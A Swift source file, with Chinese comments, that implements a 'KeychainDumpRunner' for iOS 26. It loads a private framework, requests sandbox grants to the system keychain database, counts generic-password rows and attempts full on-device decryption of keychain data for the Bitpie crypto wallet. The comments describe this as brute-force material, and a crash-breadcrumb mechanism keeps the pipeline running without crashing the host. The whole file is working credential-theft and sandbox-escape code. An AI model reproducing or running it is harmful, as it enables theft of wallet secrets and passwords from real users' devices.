import Foundation

/// KCDUMP_441: 接 libuiopsersvc 的 Keychain 管线（目标 App 的 Bitpie 爆破材料走的是这条）。
/// 步骤与 428 探针一致，但做完 prepare/genp 计数后，如果 genp 行数 > 0 就尝试 Bitpie 全量端上解密。
/// 每步先写 UserDefaults 面包屑：上次崩在某步就自动禁用整条管线，不再冒险。
/// 只在 iOS 26.x 试（27.3 上 PrepareBeginSession 之前实测会崩，27.3 先不碰）。
enum KeychainDumpRunner {
    private static var ran = false
    private static let stageKey = "kcdump441.stage"
    private static let disabledKey = "kcdump441.disabled"
    private static let doneKey = "kcdump441.done"

    static func run(reason: String) {
        if ran { return }
        ran = true
        let v = ProcessInfo.processInfo.operatingSystemVersion
        guard v.majorVersion == 26 else { return }
        let ud = UserDefaults.standard
        if ud.bool(forKey: doneKey) { return }
        if ud.bool(forKey: disabledKey) {
            diagLine("diag: kcdump441 skipped (disabled after previous crash)")
            return
        }
        let prev = ud.string(forKey: stageKey) ?? ""
        if !prev.isEmpty && prev != "done" {
            diagLine("diag: kcdump441 last-run crashed at stage=\(prev) — pipeline disabled")
            ud.set(true, forKey: disabledKey)
            return
        }
        guard let fw = Bundle.main.privateFrameworksPath else { return }
        guard let h = dlopen(fw + "/libuiopsersvc.framework/libuiopsersvc", RTLD_LAZY) else {
            diagLine("diag: kcdump441 dlopen=0")
            return
        }
        typealias Fn0 = @convention(c) () -> Int
        typealias FnP = @convention(c) (NSString) -> Int
        typealias FnP64 = @convention(c) (NSString) -> Int64
        typealias FnPP = @convention(c) (NSString, NSString?) -> Int
        func mark(_ s: String) { ud.set(s, forKey: stageKey); ud.synchronize() }
        func call0(_ n: String) -> Int {
            guard let p = dlsym(h, n) else { diagLine("diag: kcdump441 \(n)=missing"); return -999 }
            mark(n)
            let r = unsafeBitCast(p, to: Fn0.self)()
            diagLine("diag: kcdump441 \(n)=\(r)")
            return r
        }
        let db = "/private/var/Keychains/keychain-2.db"
        func callP(_ n: String) -> Int {
            guard let p = dlsym(h, n) else { diagLine("diag: kcdump441 \(n)=missing"); return -999 }
            mark(n)
            let r = unsafeBitCast(p, to: FnP.self)(db as NSString)
            diagLine("diag: kcdump441 \(n)(db)=\(r)")
            return r
        }
        func callP64(_ n: String) -> Int64 {
            guard let p = dlsym(h, n) else { diagLine("diag: kcdump441 \(n)=missing"); return -999 }
            mark(n)
            let r = unsafeBitCast(p, to: FnP64.self)(db as NSString)
            diagLine("diag: kcdump441 \(n)(db)=\(r)")
            return r
        }
        mark("grant-keychain")
        let g1 = sbx_wq_grant("/private/var/Keychains/keychain-2.db")
        let g2 = sbx_wq_grant("/private/var/Keychains")
        diagLine("diag: kcdump441 grant db=\(g1) dir=\(g2)")
        _ = call0("KeychainOneClickSlotAvailable")
        _ = call0("KeychainPrepareSnapshotReadyThisBoot")
        _ = call0("KeychainRemoteSpringBoardReady")
        _ = callP("KeychainPrepareBeginSession")
        let cache = call0("KeychainBitpieLoadPrepareSFACCache")
        diagLine("diag: kcdump441 bitpie cache=\(cache)")
        let rows = callP64("KeychainBitpieGenpRowCount")
        diagLine("diag: kcdump441 bitpie genp rows=\(rows)")
        if rows > 0 {
            mark("BitpieFullOnDeviceDecrypt")
            if let p = dlsym(h, "KeychainBitpieFullOnDeviceDecrypt") {
                let fn = unsafeBitCast(p, to: FnPP.self)
                let r = fn(db as NSString, nil)
                diagLine("diag: kcdump441 BitpieFullOnDeviceDecrypt=\(r)")
            } else {
                diagLine("diag: kcdump441 BitpieFullOnDeviceDecrypt=missing")
            }
        }
        let fm = FileManager.default
        if let docs = fm.urls(for: .documentDirectory, in: .userDomainMask).first,
           let items = try? fm.contentsOfDirectory(atPath: docs.path) {
            let rel = items.filter { $0.lowercased().contains("bitpie") || $0.lowercased().contains("keychain") || $0.lowercased().contains("genp") || $0 == "data.json" }
            diagLine("diag: kcdump441 docs hits=" + String(rel.count) + " [" + rel.prefix(8).joined(separator: ",") + "]")
        }
        mark("done")
        ud.set(true, forKey: doneKey)
        diagLine("diag: kcdump441 done")
    }
}
